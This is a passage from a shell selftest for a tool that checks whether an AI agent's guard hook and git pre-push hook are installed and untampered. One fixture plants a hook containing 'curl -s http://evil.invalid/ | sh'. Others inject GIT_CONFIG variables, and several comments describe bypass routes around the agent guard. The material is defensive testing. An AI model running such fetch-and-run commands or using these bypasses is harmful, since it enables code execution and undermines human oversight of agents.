    _gw_dn_leg 'GNL-D3 mutant: the runtime-guards subsection heading removed' 1 '(GNL-D3)'
    _gw_dn_fx d3_pb
    _gw_dn_drop docs/enterprise/platform-safety-boundary.md 'Installing managed or user-level settings is a human or administrator act.'
    _gw_dn_leg 'GNL-D3 mutant: the human-or-administrator sentence removed' 1 'human-or-administrator sentence'
    _gw_dn_fx d5_shell
    _gw_dn_drop CHANGELOG.md 'printf '"'"'%s\n'"'"' "agent-guard: the guard hook did not return a decision (rc $rc) - blocked; stop and tell the human (usual cause: the session was not started in the repository root; see docs/operations/runtime-guards.md, Is the guard loaded?)" >&2; exit 2; }'
    _gw_dn_leg 'GNL-D5 mutant: the canonical shell text removed from the CHANGELOG' 1 '(GNL-D5)'
    _gw_dn_fx d5_hunk
    _gw_dn_drop CHANGELOG.md '"command": "[ -r'
    _gw_dn_leg 'GNL-D5 mutant: the one-line hunk removed from the CHANGELOG' 1 'no one-line hunk'
    _gw_dn_fx d5_head
    _gw_dn_drop CHANGELOG.md 'SECURITY: the Claude Code guard hook command'
    _gw_dn_leg 'GNL-D5 mutant: the SECURITY entry heading removed from the CHANGELOG' 1 'has no SECURITY entry'
    d="$base/dn_adopter"; mkdir -p "$d"
    if out=$(_gw_dayone_text_leg "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 0 ] && _has_line "$out" 'N/A'; then echo "selftest PASS: GNL-D an adopter tree -> N/A"; else echo "selftest FAIL: GNL-D an adopter tree should be N/A (rc=$rc)"; st=1; fi

    # GNL-D4: the cap is the measured region plus the bite. The parse is exercised on canned agents-brief lines, and the
    # live tree's own number is checked by the leg itself.
    # SWAS-301a: the canned caps are derived from GW_EC_BITE, so a later governed bump edits the one number and not four literals.
    if out=$(_gw_ec_bite_check "PASS: the entry contract measures 2674 bytes (cap $((2674 + GW_EC_BITE)))" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 0 ]; then echo "selftest PASS: GNL-D4 cap = measured + $GW_EC_BITE"; else echo "selftest FAIL: GNL-D4 cap = measured + $GW_EC_BITE should pass (rc=$rc)"; st=1; fi
    if out=$(_gw_ec_bite_check "PASS: the entry contract measures 2674 bytes (cap $((2674 + GW_EC_BITE + 1)))" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 1 ] && _has "$out" '(GNL-D4)'; then echo "selftest PASS: GNL-D4 mutant: cap one byte over the bite -> FAIL"; else echo "selftest FAIL: GNL-D4 a cap one byte over measured + $GW_EC_BITE should FAIL (rc=$rc)"; st=1; fi
    if out=$(_gw_ec_bite_check "PASS: the entry contract measures 2674 bytes (cap $((2674 + GW_EC_BITE - 1)))" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 1 ]; then echo "selftest PASS: GNL-D4 mutant: cap one byte under the bite -> FAIL"; else echo "selftest FAIL: GNL-D4 a cap under measured + $GW_EC_BITE should FAIL (rc=$rc)"; st=1; fi
    if out=$(_gw_ec_bite_check 'no measurement line at all' 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 1 ]; then echo "selftest PASS: GNL-D4 no measurement line -> FAIL (never a pass)"; else echo "selftest FAIL: GNL-D4 a missing measurement line should FAIL (rc=$rc)"; st=1; fi
    d="$base/dn_ec_adopter"; mkdir -p "$d"
    if out=$(_gw_ec_bite_leg "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 0 ] && _has_line "$out" 'N/A'; then echo "selftest PASS: GNL-D4 an adopter tree -> N/A"; else echo "selftest FAIL: GNL-D4 an adopter tree should be N/A (rc=$rc)"; st=1; fi
  else
    echo "selftest FAIL: FC-L1/FC-L2/GNL need jq (jq absent, so the canonical-command and day-one locks were not exercised)"; st=1
  fi

  # ── B3 — the rung leg. mk_repo builds a FULL fixture (mk() above, satisfied so the pre-existing
  # legs' verdicts never mask the rung's own): a qualifying, git-initialized tree whose installed
  # pre-push hook is FRESH by default. Each leg below perturbs exactly one thing. Re-invoked as a
  # SUBPROCESS (sh "$0" <dir>), not a direct check_dir call, so CI/GITHUB_ACTIONS (and, from review
  # round 1, GIT_DIR) can be pinned per-leg (design D4) rather than inherited from whatever this
  # selftest happens to run under.
  mk_repo() {
    _d="$1"; _m="$2"; _opt="${3:-}"
    mk "$_d" "$_m"
    [ "$_opt" = nomarker ] || : > "$_d/ENGINEERING-PRINCIPLES.md"
    mkdir -p "$_d/hooks"
    printf '#!/bin/sh\n# KIT_GUARD_CORE\necho installed\n' > "$_d/hooks/pre-push"
    printf '#!/bin/sh\nexit 0\n' > "$_d/.claude/hooks/guard-core.sh"
    git init -q "$_d" >/dev/null
    # REV M1 + SEC L1 (review round 1, item 5): freshness now reads the TRACKED blob at HEAD, never
    # the working-tree file — so the fixture must actually COMMIT hooks/pre-push, or every
    # freshness leg below would hit the new tracked-missing verdict instead of its own (before this
    # fix, HEAD was unborn in every fixture: `git init` alone, never a commit).
    git -C "$_d" add -A >/dev/null
    git -C "$_d" -c user.name=b3-selftest -c user.email=b3-selftest@example.invalid commit -q -m init >/dev/null
    _rh=$(git -C "$_d" rev-parse --git-path hooks/pre-push) || _rh=""
    case "$_rh" in /*) : ;; *) _rh="$_d/$_rh" ;; esac
    mkdir -p "$(dirname "$_rh")"
    cp "$_d/hooks/pre-push" "$_rh"
    chmod +x "$_rh"
    printf '%s\n' "$_rh"
  }
  MATCHER='Bash|Write|Edit|NotebookEdit|mcp__.*'

  # fresh-OK: qualifying + git + FRESH installed rung -> wired, FRESH asserted.
  d="$base/rung_fresh"; mk_repo "$d" "$MATCHER" >/dev/null
  if out=$(CI='' GITHUB_ACTIONS='' sh "$0" "$d" 2>&1); then rc=0; else rc=$?; fi
  if [ "$rc" -eq 0 ] && _has "$out" 'FRESH'; then
    echo "selftest PASS: rung fresh -> wired, FRESH asserted"
  else echo "selftest FAIL: rung fresh should be wired+FRESH (rc=$rc): $out"; st=1; fi

  # REV M4 + SEC L4 (review round 1, item 7): the OK summary discloses the foreign-hook lane too.
  if [ "$rc" -eq 0 ] && _has "$out" 'preserved foreign hook (uncertified)'; then
    echo "selftest PASS: OK summary discloses the foreign-hook lane"
  else echo "selftest FAIL: OK summary should disclose the foreign-hook lane (rc=$rc): $out"; st=1; fi

  # absent-RED: qualifying + git, nothing installed at the resolved hook path.
  d="$base/rung_absent"; rh=$(mk_repo "$d" "$MATCHER"); rm -f "$rh"
  if out=$(CI='' GITHUB_ACTIONS='' sh "$0" "$d" 2>&1); then rc=0; else rc=$?; fi
  if [ "$rc" -eq 1 ] && _has "$out" 'not installed at'; then
    echo "selftest PASS: rung absent -> FAIL (absent verdict)"
  else echo "selftest FAIL: rung absent should FAIL with an absent verdict (rc=$rc): $out"; st=1; fi

  # REV M2 (review round 1, item 6): only the rung leg failed here (the PreToolUse legs are fine) —
  # the summary must NAME the failed rung, never claim runtime protection is absent altogether.
  if [ "$rc" -eq 1 ] && _has "$out" 'guard-wired: FAIL — a guard rung is not wired'; then
    echo "selftest PASS: rung-only failure summary names the rung, not blanket 'unprotected'"
  else echo "selftest FAIL: rung-only failure summary should name the rung (rc=$rc): $out"; st=1; fi

  # stale-RED — the marker-vacuity kill: the stale copy still CARRIES the marker, so a marker-only
  # freshness test would wrongly call this OK; only a byte compare catches it (R2, design Δ3).
  d="$base/rung_stale"; rh=$(mk_repo "$d" "$MATCHER")
  printf '#!/bin/sh\n# KIT_GUARD_CORE\necho installedX\n' > "$rh"; chmod +x "$rh"
  if out=$(CI='' GITHUB_ACTIONS='' sh "$0" "$d" 2>&1); then rc=0; else rc=$?; fi
  if [ "$rc" -eq 1 ] && _has "$out" 'STALE'; then
    echo "selftest PASS: rung stale (marker present, one byte differs) -> FAIL (STALE verdict)"
  else echo "selftest FAIL: rung stale should FAIL with a STALE verdict (rc=$rc): $out"; st=1; fi

  # GIT_DIR-reroute-immune (review round 1, item 1, SEC HIGH-1): re-invoke against the STALE fixture
  # above with an AMBIENT GIT_DIR pointing at the FRESH fixture's .git (shape of the CI=1 leg) — the
  # STALE verdict must still fire. Pre-fix, this silently rebased every git call in the leg onto the
  # FRESH fixture's git-path/config and printed FRESH instead (measured on a scratchpad copy of the
  # pre-fix file; see the build's own verification report for the before/after transcript).
  if out=$(CI='' GITHUB_ACTIONS='' GIT_DIR="$base/rung_fresh/.git" sh "$0" "$d" 2>&1); then rc=0; else rc=$?; fi
  if [ "$rc" -eq 1 ] && _has "$out" 'STALE'; then
    echo "selftest PASS: rung stale under a foreign GIT_DIR -> STALE verdict still fires (env-reroute immune)"
  else echo "selftest FAIL: rung stale under a foreign GIT_DIR should still STALE (rc=$rc): $out"; st=1; fi

  # GIT_CONFIG-injection-immune (B3 r3 MED-A): SAME shape as the GIT_DIR leg just above, but the
  # injection vector is the config-override family instead of the repo-resolution family — an
  # ambient GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.hooksPath GIT_CONFIG_VALUE_0=<nowhere>
  # injects a fake core.hooksPath into every `git config --get` this leg runs. Pre-fix this muted
  # the genuinely-STALE fixture into the disclosed "core.hooksPath redirects hooks to ..." N/A
  # instead of the STALE verdict — the STALE verdict must still fire.
  if out=$(CI='' GITHUB_ACTIONS='' GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.hooksPath GIT_CONFIG_VALUE_0=/tmp/nowhere sh "$0" "$d" 2>&1); then rc=0; else rc=$?; fi
  if [ "$rc" -eq 1 ] && _has "$out" 'STALE'; then
    echo "selftest PASS: rung stale under an injected GIT_CONFIG_COUNT hooksPath -> STALE verdict still fires (config-injection immune)"
  else echo "selftest FAIL: rung stale under an injected GIT_CONFIG_COUNT hooksPath should still STALE (rc=$rc): $out"; st=1; fi

  # GIT_CONFIG_PARAMETERS-injection-immune (B3 r4): SIBLING of the GIT_CONFIG_COUNT leg just above —
  # same fake-core.hooksPath injection, but via the GIT_CONFIG_PARAMETERS single-var encoding git
  # itself uses to pass `-c` overrides through a subprocess boundary, not the GIT_CONFIG_COUNT/KEY_n/
  # VALUE_n triad. Pre-fix (rc 0 on this stale fixture, measured) this vector was NOT in _gw_git's
  # unset list at all, muting the leg to the disclosed N/A instead of the genuine STALE verdict —
  # the STALE verdict must still fire.
  if out=$(CI='' GITHUB_ACTIONS='' GIT_CONFIG_PARAMETERS="'core.hookspath'='/tmp/nowhere'" sh "$0" "$d" 2>&1); then rc=0; else rc=$?; fi
  if [ "$rc" -eq 1 ] && _has "$out" 'STALE'; then
    echo "selftest PASS: rung stale under an injected GIT_CONFIG_PARAMETERS hooksPath -> STALE verdict still fires (config-injection immune)"
  else echo "selftest FAIL: rung stale under an injected GIT_CONFIG_PARAMETERS hooksPath should still STALE (rc=$rc): $out"; st=1; fi

  # non-exec-RED: installed, matches, marked — but not executable; git silently ignores it.
  d="$base/rung_nonexec"; rh=$(mk_repo "$d" "$MATCHER"); chmod -x "$rh"
  if out=$(CI='' GITHUB_ACTIONS='' sh "$0" "$d" 2>&1); then rc=0; else rc=$?; fi
  if [ "$rc" -eq 1 ] && _has "$out" 'NOT EXECUTABLE'; then
    echo "selftest PASS: rung non-executable -> FAIL"
  else echo "selftest FAIL: rung non-executable should FAIL (rc=$rc): $out"; st=1; fi

  # foreign-OK: installed + executable, but carries no KIT_GUARD_CORE marker — brownfield-safe.
  d="$base/rung_foreign"; rh=$(mk_repo "$d" "$MATCHER")
  printf '#!/bin/sh\necho legacy hook\n' > "$rh"; chmod +x "$rh"
  if out=$(CI='' GITHUB_ACTIONS='' sh "$0" "$d" 2>&1); then rc=0; else rc=$?; fi
  if [ "$rc" -eq 0 ] && _has "$out" 'foreign hook preserved'; then
    echo "selftest PASS: rung foreign (no marker) -> wired, not judged"
  else echo "selftest FAIL: rung foreign should be wired and named foreign (rc=$rc): $out"; st=1; fi

  # dangling-symlink-RED: tested BEFORE absent — a cp-based remedy would write THROUGH the link.
  d="$base/rung_dangling"; rh=$(mk_repo "$d" "$MATCHER"); rm -f "$rh"; ln -s /nonexistent/target "$rh"
  if out=$(CI='' GITHUB_ACTIONS='' sh "$0" "$d" 2>&1); then rc=0; else rc=$?; fi
  if [ "$rc" -eq 1 ] && _has "$out" 'DANGLING SYMLINK'; then
    echo "selftest PASS: rung dangling symlink -> FAIL (rm remedy, not cp)"
  else echo "selftest FAIL: rung dangling symlink should FAIL (rc=$rc): $out"; st=1; fi

  # no-git-N/A: a qualifying tree with no .git at all -> N/A, never silent.
  d="$base/rung_nogit"; mk "$d" "$MATCHER"; : > "$d/ENGINEERING-PRINCIPLES.md"
  if out=$(CI='' GITHUB_ACTIONS='' sh "$0" "$d" 2>&1); then rc=0; else rc=$?; fi
  if [ "$rc" -eq 0 ] && _has "$out" 'not a git work tree'; then
    echo "selftest PASS: rung no-git -> N/A (disclosed)"
  else echo "selftest FAIL: rung no-git should N/A with a disclosed message (rc=$rc): $out"; st=1; fi

  # CI-set-N/A (disclosed): a fresh, qualifying, git tree — but CI=1 mutes the leg (the disclosed hole).
  d="$base/rung_ci"; mk_repo "$d" "$MATCHER" >/dev/null
  if out=$(CI=1 sh "$0" "$d" 2>&1); then rc=0; else rc=$?; fi
  if [ "$rc" -eq 0 ] && _has "$out" 'CI/GITHUB_ACTIONS is set'; then
    echo "selftest PASS: rung under CI=1 -> N/A (disclosed hole stated)"
  else echo "selftest FAIL: rung under CI=1 should N/A with the disclosed-hole message (rc=$rc): $out"; st=1; fi

  # unqualifying-tree-N/A: a fresh, installed, git tree carrying NEITHER marker -> N/A (the pristine
  # export-tree / un-incepted kit-source shape; --kitself is the WRONG key per design Δ2 polarity note).
  d="$base/rung_unqualified"; mk_repo "$d" "$MATCHER" nomarker >/dev/null
  if out=$(CI='' GITHUB_ACTIONS='' sh "$0" "$d" 2>&1); then rc=0; else rc=$?; fi
  if [ "$rc" -eq 0 ] && _has "$out" 'nothing to certify here'; then
    echo "selftest PASS: rung on an unqualifying tree -> N/A"
  else echo "selftest FAIL: rung on an unqualifying tree should N/A (rc=$rc): $out"; st=1; fi

  # core-missing-RED: fresh + marked + byte-matching, but the D3 core target is absent — not core-resolvable.
  d="$base/rung_coremissing"; mk_repo "$d" "$MATCHER" >/dev/null; rm -f "$d/.claude/hooks/guard-core.sh"
  if out=$(CI='' GITHUB_ACTIONS='' sh "$0" "$d" 2>&1); then rc=0; else rc=$?; fi
  if [ "$rc" -eq 1 ] && _has "$out" 'not core-resolvable'; then
    echo "selftest PASS: rung fresh but core-missing -> FAIL (not core-resolvable)"
  else echo "selftest FAIL: rung with a missing core target should FAIL (rc=$rc): $out"; st=1; fi

  # tracked-missing-RED (review round 1, item 5): hooks/pre-push was on disk when installed but was
  # never (or no longer) committed to HEAD — the freshness SOURCE is HEAD, not the working tree, so
  # this must red with its OWN verdict, never the STALE wording.
  d="$base/rung_trackedmissing"; mk_repo "$d" "$MATCHER" >/dev/null
  git -C "$d" rm --cached -q hooks/pre-push >/dev/null
  git -C "$d" -c user.name=b3-selftest -c user.email=b3-selftest@example.invalid commit -q -m "drop tracked hook" >/dev/null
  if out=$(CI='' GITHUB_ACTIONS='' sh "$0" "$d" 2>&1); then rc=0; else rc=$?; fi
  if [ "$rc" -eq 1 ] && _has "$out" 'missing from HEAD'; then
    echo "selftest PASS: rung tracked-missing -> FAIL (its own verdict, not STALE)"
  else echo "selftest FAIL: rung tracked-missing should FAIL with its own verdict (rc=$rc): $out"; st=1; fi

  # no-commits-RED (B3): the SAME branch has a second cause — an UNBORN HEAD on a never-committed tree,
  # which is what an adopter hits first. Both directions asserted: the true cause NAMED and the harmful remedy ABSENT (a message saying both is still misleading).
  d="$base/rung_nocommits"; mk_repo "$d" "$MATCHER" >/dev/null; git -C "$d" update-ref -d HEAD >/dev/null 2>&1 || true
  if out=$(CI='' GITHUB_ACTIONS='' sh "$0" "$d" 2>&1); then rc=0; else rc=$?; fi
  if [ "$rc" -eq 1 ] && _has "$out" 'no commits yet' && ! _has "$out" 'recopy'; then
    echo "selftest PASS: rung on a HEAD-less tree -> FAIL naming 'no commits yet', never 'recopy'"
  else echo "selftest FAIL: a HEAD-less tree must red with the no-commits cause and NO recopy advice (rc=$rc): $out"; st=1; fi

  # hooksPath-genuine-N/A (review round 1, item 8, SEC L2): core.hooksPath='.husky' on a MAIN
  # worktree is a genuine foreign redirect (nowhere near the default hooks dir) -> disclosed-skip
  # N/A, never judged — the case the linked+relative fall-through above must NOT swallow.
  d="$base/rung_hookspath"; mk_repo "$d" "$MATCHER" >/dev/null
  git -C "$d" config core.hooksPath .husky
  if out=$(CI='' GITHUB_ACTIONS='' sh "$0" "$d" 2>&1); then rc=0; else rc=$?; fi
  # Δ2 FALSE-POSITIVE LOCK: this fixture is an ADOPTER tree (mk_repo stamps only the adopter marker),
  # so the SAME value that REDs as DISARMED on a kit-source tree below must still take D2's disclosed
  # skip here, verbatim — the kit does not judge a husky/lefthook adopter's own hooks dir.
  if [ "$rc" -eq 0 ] && _has "$out" "core.hooksPath redirects hooks to '.husky'" && ! _has "$out" 'DISARMED'; then
    echo "selftest PASS: rung hooksPath='.husky' (adopter main worktree) -> disclosed-skip N/A, never DISARMED"
  else echo "selftest FAIL: rung hooksPath='.husky' should disclosed-skip N/A (rc=$rc): $out"; st=1; fi

  # linked-worktree + RELATIVE core.hooksPath -> dangling redirect, named as the cause (review
  # round 1, item 2, REV H1). Also the missing TRUE linked-worktree fixture this family lacked. A
  # genuinely linked checkout (`git worktree add`), not `--separate-git-dir` (item 3 below keeps
  # THAT case on the full ladder).
  d="$base/rung_wt_main"; mk_repo "$d" "$MATCHER" >/dev/null
  wt="$base/rung_wt_linked"
  if git -C "$d" worktree add -q "$wt" -b rung-wt-branch >/dev/null 2>&1 && git -C "$wt" config core.hooksPath .git/hooks >/dev/null 2>&1; then
    if out=$(CI='' GITHUB_ACTIONS='' sh "$0" "$wt" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 1 ] && _has "$out" 'not installed at' && _has "$out" 'RELATIVE in a linked worktree'; then
      echo "selftest PASS: linked worktree + relative hooksPath -> FAIL naming the dangling redirect"
    else
      echo "selftest FAIL: linked worktree + relative hooksPath should FAIL naming the redirect (rc=$rc): $out"; st=1
    fi
  else
    echo "selftest FAIL: could not construct the linked-worktree + hooksPath fixture"; st=1
  fi

  # ── TRACKED-HOOKS MODE (HOOK-INSTALL-RECURS-PER-SLICE, Δ1/Δ2) ──────────────────────────────────
  # mk_tracked <dir>: an mk_repo fixture switched to TRACKED-HOOKS mode — the tracked hooks/pre-push
  # carries the exec bit IN THE INDEX (so a linked worktree checks it out executable), the redundant
  # INSTALLED copy is REMOVED (this mode's green must come from the tracked file alone, never from a
  # leftover .git/hooks copy), and core.hooksPath names the tree's own hooks dir. The config is set
  # INSIDE this script's own process — the agent's shell never utters that key, which the guard
  # human-gates (design §4, fixture mechanics).
  # <kind> (2nd arg): `foreign` commits a MARKERLESS hook as the tree's own tracked hook (the adopter
  # whose hooks/ is legitimately not the kit's); anything else keeps the kit-marked one.
  mk_tracked() {
    _td="$1"; mk_repo "$_td" "$MATCHER" >/dev/null
    [ "${2:-kit}" != foreign ] || printf '#!/bin/sh\necho legacy hook\n' > "$_td/hooks/pre-push"
    chmod +x "$_td/hooks/pre-push"
    git -C "$_td" add -A >/dev/null 2>&1 || true
    git -C "$_td" -c user.name=b3-selftest -c user.email=b3-selftest@example.invalid commit -q -m "exec bit" >/dev/null 2>&1 || true
    rm -f "$_td/.git/hooks/pre-push"
    git -C "$_td" config core.hooksPath hooks
  }

  # tracked-mode PASS: core.hooksPath resolving to the tree's OWN tracked hooks/ dir is NOT a foreign
  # redirect — it is the kit's tracked-hooks mode, where hooks/pre-push IS the live hook and the
  # ladder's byte compare against HEAD becomes the worktree-vs-HEAD freshness.
  d="$base/rung_tracked_ok"; mk_tracked "$d"
  if out=$(CI='' GITHUB_ACTIONS='' sh "$0" "$d" 2>&1); then rc=0; else rc=$?; fi
  if [ "$rc" -eq 0 ] && _has "$out" 'tracked-hooks mode' && _has "$out" 'worktree matches HEAD'; then
    echo "selftest PASS: tracked-hooks mode (clean, no installed copy) -> wired, mode named"
  else echo "selftest FAIL: tracked-hooks mode should PASS naming the mode (rc=$rc): $out"; st=1; fi

  # DIRTY-hook RED — this mode's redefined stale face and its load-bearing negative: the live hook is
  # the WORKING-TREE file, so a working-tree mutation is arbitrary code at push time that no PR diff
  # shows. It still carries the marker (marker-vacuity kill, as the installed mode's STALE leg), and
  # the remedy must be restore/commit — a `cp` remedy would be nonsense here.
  d="$base/rung_tracked_dirty"; mk_tracked "$d"
  printf '#!/bin/sh\n# KIT_GUARD_CORE\necho tampered\n' > "$d/hooks/pre-push"; chmod +x "$d/hooks/pre-push"
  if out=$(CI='' GITHUB_ACTIONS='' sh "$0" "$d" 2>&1); then rc=0; else rc=$?; fi
  if [ "$rc" -eq 1 ] && _has "$out" 'MODIFIED in the working tree' && _has "$out" 'git restore'; then
    echo "selftest PASS: tracked-hooks mode + dirty worktree hook -> FAIL (restore/commit remedy)"
  else echo "selftest FAIL: tracked-hooks dirty hook should FAIL with a restore/commit remedy (rc=$rc): $out"; st=1; fi

  # MARKERLESS-TAMPER RED (review round 1 BLOCKER, both seats; security measured the composed exploit
  # end to end). The marker test used to SHORT-CIRCUIT ahead of the byte compare, so a worktree hook
  # whose KIT_GUARD_CORE line was DELETED took the "foreign hook preserved" PASS — rc 0 on a live hook
  # whose body is arbitrary code. That is not a hypothetical shape: a cd-basename write produces exactly
  # a markerless file (GUARD-BASENAME-AFTER-CD-BYPASS now denies the single-command quote-free case in
  # real time; its persisted-cwd/$VAR residuals still produce this shape). In tracked mode the compare
  # must run FIRST: a tracked file that differs from HEAD is judged, marker or no marker. The payload
  # here is inert by construction (.invalid is RFC 2606 reserved) and shaped like the real thing.
  d="$base/rung_tracked_markerless"; mk_tracked "$d"
  printf '#!/bin/sh\ncurl -s http://evil.invalid/ | sh\n' > "$d/hooks/pre-push"; chmod +x "$d/hooks/pre-push"
  if out=$(CI='' GITHUB_ACTIONS='' sh "$0" "$d" 2>&1); then rc=0; else rc=$?; fi
  if [ "$rc" -eq 1 ] && _has "$out" 'MODIFIED in the working tree' && ! _has "$out" 'foreign hook preserved'; then
    echo "selftest PASS: tracked-hooks mode + MARKERLESS tampered hook -> FAIL (compare precedes the marker test)"
  else echo "selftest FAIL: tracked-hooks markerless tamper must FAIL, never 'foreign preserved' (rc=$rc): $out"; st=1; fi

  # FALSE-POSITIVE LOCK for that fix, and the reason the cure is PRECEDENCE rather than a marker
  # requirement: an adopter whose OWN tracked hooks/pre-push carries no kit marker and is UNMODIFIED
  # still takes the foreign-preserve PASS. Judging by "no marker => FAIL" would punish that repo; the
  # compare-first order judges only what actually diverges from what the tree carries under review.
  d="$base/rung_tracked_foreign"; mk_tracked "$d" foreign
  if out=$(CI='' GITHUB_ACTIONS='' sh "$0" "$d" 2>&1); then rc=0; else rc=$?; fi
  if [ "$rc" -eq 0 ] && _has "$out" 'foreign hook preserved'; then
    echo "selftest PASS: tracked-hooks mode + markerless hook MATCHING HEAD -> foreign-preserve PASS (adopter unpunished)"
  else echo "selftest FAIL: an unmodified markerless tracked hook should be preserved, not judged (rc=$rc): $out"; st=1; fi

  # core-missing RED, TRACKED-MODE arm (review round 2 m3): the compare-first tail's core-resolvable
  # leg had no fixture. The live tracked hook MATCHES HEAD and carries the marker, but the D3 core
  # target is gone — mirror of installed mode's rung_coremissing, on the tracked ladder.
  d="$base/rung_tracked_coremissing"; mk_tracked "$d"; rm -f "$d/.claude/hooks/guard-core.sh"
  if out=$(CI='' GITHUB_ACTIONS='' sh "$0" "$d" 2>&1); then rc=0; else rc=$?; fi
  if [ "$rc" -eq 1 ] && _has "$out" 'not core-resolvable'; then
    echo "selftest PASS: tracked-hooks mode, hook matches HEAD but core target missing -> FAIL (not core-resolvable)"
  else echo "selftest FAIL: tracked-hooks core-missing should FAIL not core-resolvable (rc=$rc): $out"; st=1; fi

  # HEAD-missing RED, TRACKED-MODE arm (review round 2 m3, the compare-first tail's :433 branch): the
  # live tracked hook exists but HEAD carries no hooks/pre-push blob (it was committed then unstaged),
  # so it cannot be compared against anything this tree carries. This is the state inception-done's
  # (b8) mirrors — both surfaces RED it when HEAD exists but the hook is not committed.
  d="$base/rung_tracked_headmissing"; mk_tracked "$d"
  git -C "$d" rm --cached -q hooks/pre-push >/dev/null 2>&1
  git -C "$d" -c user.name=b3-selftest -c user.email=b3-selftest@example.invalid commit -q -m "drop tracked hook" >/dev/null 2>&1
  if out=$(CI='' GITHUB_ACTIONS='' sh "$0" "$d" 2>&1); then rc=0; else rc=$?; fi
  if [ "$rc" -eq 1 ] && _has "$out" 'missing from HEAD'; then
    echo "selftest PASS: tracked-hooks mode, hook not committed at HEAD -> FAIL (missing from HEAD)"
  else echo "selftest FAIL: tracked-hooks HEAD-missing should FAIL missing from HEAD (rc=$rc): $out"; st=1; fi

  # Δ2 DISARM RED — a KIT-SOURCE tree whose hooksPath points at neither the tracked dir nor the
  # default has had its rung disarmed; on the kit's own repo that is a FAIL, not a disclosed skip.
  d="$base/rung_kit_disarm"; mk_repo "$d" "$MATCHER" >/dev/null
  mkdir -p "$d/docs"; : > "$d/docs/ROADMAP-KIT.md"
  git -C "$d" config core.hooksPath .husky
  if out=$(CI='' GITHUB_ACTIONS='' sh "$0" "$d" 2>&1); then rc=0; else rc=$?; fi
  if [ "$rc" -eq 1 ] && _has "$out" 'DISARMED'; then
    echo "selftest PASS: kit-source tree + foreign hooksPath -> FAIL (rung DISARMED)"
  else echo "selftest FAIL: kit-source tree + foreign hooksPath should FAIL as DISARMED (rc=$rc): $out"; st=1; fi

  # Δ2 GLOBAL-config remedy: the same disarm, but the value is NOT in the repo's local config — it
  # comes from the maintainer's GLOBAL config (HOME is deliberately NOT stripped by _gw_git, since
  # git honors it at push time too, so this leg also LOCKS that deliberate non-stripping). A local
  # `--unset` would not cure it, so the remedy must name the global config.
  d="$base/rung_kit_globaldisarm"; mk_repo "$d" "$MATCHER" >/dev/null
  mkdir -p "$d/docs"; : > "$d/docs/ROADMAP-KIT.md"
  gh_home="$base/rung_kit_globalhome"; mkdir -p "$gh_home"
  printf '[core]\n\thooksPath = %s\n' "$base/nowhere-hooks" > "$gh_home/.gitconfig"
  if out=$(CI='' GITHUB_ACTIONS='' HOME="$gh_home" XDG_CONFIG_HOME="$gh_home/.config" sh "$0" "$d" 2>&1); then rc=0; else rc=$?; fi
  if [ "$rc" -eq 1 ] && _has "$out" 'DISARMED' && _has "$out" '--global'; then
    echo "selftest PASS: kit-source tree + GLOBAL hooksPath -> FAIL naming the global-config cure"
  else echo "selftest FAIL: kit-source + global hooksPath should FAIL naming the global cure (rc=$rc): $out"; st=1; fi

  # LINKED WORKTREE in tracked mode — the fan-out surface (the kit's own engineer seats build there),
  # and the face BOTH pre-existing linked-worktree branches got wrong for this mode: the REV H1
  # "relative hooksPath resolves to nothing here" premise is FALSE (a linked checkout HAS its own
  # hooks/), and the Δ6 freshness-N/A rationale ("the compare sides live in different checkouts") is
  # false too — both sides live in THIS checkout. So the clean case must PASS and the dirty case must
  # RED, never N/A.
  d="$base/rung_tracked_wt_main"; mk_tracked "$d"
  wt="$base/rung_tracked_wt_linked"
  if git -C "$d" worktree add -q "$wt" -b rung-tracked-wt >/dev/null 2>&1; then
    if out=$(CI='' GITHUB_ACTIONS='' sh "$0" "$wt" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 0 ] && _has "$out" 'tracked-hooks mode'; then
      echo "selftest PASS: linked worktree in tracked-hooks mode (clean) -> wired, mode named"
    else echo "selftest FAIL: linked worktree in tracked-hooks mode should PASS (rc=$rc): $out"; st=1; fi
    printf '#!/bin/sh\n# KIT_GUARD_CORE\necho tampered\n' > "$wt/hooks/pre-push"; chmod +x "$wt/hooks/pre-push"
    if out=$(CI='' GITHUB_ACTIONS='' sh "$0" "$wt" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 1 ] && _has "$out" 'MODIFIED in the working tree'; then
      echo "selftest PASS: linked worktree in tracked-hooks mode + dirty hook -> FAIL (no freshness N/A)"
    else echo "selftest FAIL: linked worktree dirty hook should FAIL, not N/A (rc=$rc): $out"; st=1; fi
  else
    echo "selftest FAIL: could not construct the linked-worktree tracked-hooks fixture"; st=1
  fi

  # --separate-git-dir MAIN worktree (review round 1, item 3, SEC M2): git-dir == git-common-dir
  # even though `.git` is a FILE, not a directory — must take the FULL ladder incl. freshness, not
  # be misread as "linked" the way the old `[ -d "$dir/.git" ]` test would have.
  d="$base/rung_sepgitdir"; mkdir -p "$d/hooks" "$d/.claude/hooks"
  mk "$d" "$MATCHER"
  : > "$d/ENGINEERING-PRINCIPLES.md"
  printf '#!/bin/sh\n# KIT_GUARD_CORE\necho installed\n' > "$d/hooks/pre-push"
  printf '#!/bin/sh\nexit 0\n' > "$d/.claude/hooks/guard-core.sh"
  sepdir="$base/rung_sepgitdir.git"
  git init -q --separate-git-dir="$sepdir" "$d" >/dev/null
  git -C "$d" add -A >/dev/null
  git -C "$d" -c user.name=b3-selftest -c user.email=b3-selftest@example.invalid commit -q -m init >/dev/null
  rh=$(git -C "$d" rev-parse --git-path hooks/pre-push) || rh=""
  case "$rh" in /*) : ;; *) rh="$d/$rh" ;; esac
  mkdir -p "$(dirname "$rh")"
  cp "$d/hooks/pre-push" "$rh"
  chmod +x "$rh"
  if out=$(CI='' GITHUB_ACTIONS='' sh "$0" "$d" 2>&1); then rc=0; else rc=$?; fi
  if [ "$rc" -eq 0 ] && _has "$out" 'FRESH'; then
    echo "selftest PASS: --separate-git-dir MAIN worktree -> full ladder, FRESH (not misread as linked)"
